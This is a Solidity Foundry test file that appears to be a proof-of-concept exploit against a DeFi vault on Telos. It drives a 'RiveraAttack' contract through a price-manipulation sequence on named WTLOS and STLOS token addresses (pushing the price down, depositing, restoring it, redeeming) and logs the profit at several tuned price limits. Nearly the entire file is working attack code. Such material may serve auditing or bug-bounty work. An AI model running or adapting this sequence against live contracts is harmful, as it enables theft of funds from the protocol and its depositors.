// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";
import "./RiveraSpot.t.sol";
contract DumpTest is Test {
    IERC20X constant WTLOS=IERC20X(0xD102cE6A4dB07D247fcc28F366A623Df0938CA9E);
    IERC20X constant STLOS=IERC20X(0xB4B01216a5Bc8F1C8A33CD990A1239030E60C905);
    uint160 constant RESTORE=uint160(88550787793668023840983285416);
    uint160 constant L30K=uint160(17679518415848078729890725251);
    function test_dump_c50() public {
        uint256 cap=50000e18; uint256 x=40000e18; uint256 dep=10000e18;
        RiveraAttack atk=new RiveraAttack();
        vm.deal(address(this),cap); atk.wrapNative{value:cap}(); atk.mintStlos(x);
        atk.pushDown(L30K); atk.deposit(dep); atk.restoreUp(RESTORE); atk.redeemAll();
        uint256 liq=WTLOS.balanceOf(address(atk)); uint256 st=STLOS.balanceOf(address(atk));
        console2.log("liqBefore",liq); console2.log("stlos",st);
        uint160[6] memory lims=[uint160(29147869410676662479573841823),uint160(17679518415848078729890725251),uint160(10723438032895153248244559718),uint160(6504256538020985011912221506),uint160(3945129629379410362911094631),uint160(1451404646985709758556457134)];
        for(uint i=0;i<6;i++){
            uint256 s2=vm.snapshotState();
            (bool ok,bytes memory ret)=address(atk).call(abi.encodeWithSelector(RiveraAttack.pushDown.selector,lims[i]));
            if(ok){console2.log("lim",i); console2.log(" gain",WTLOS.balanceOf(address(atk))-liq); console2.log(" remStlos",STLOS.balanceOf(address(atk)));}
            else {console2.log("lim",i,"fail");}
            vm.revertToState(s2);
        }
    }
}
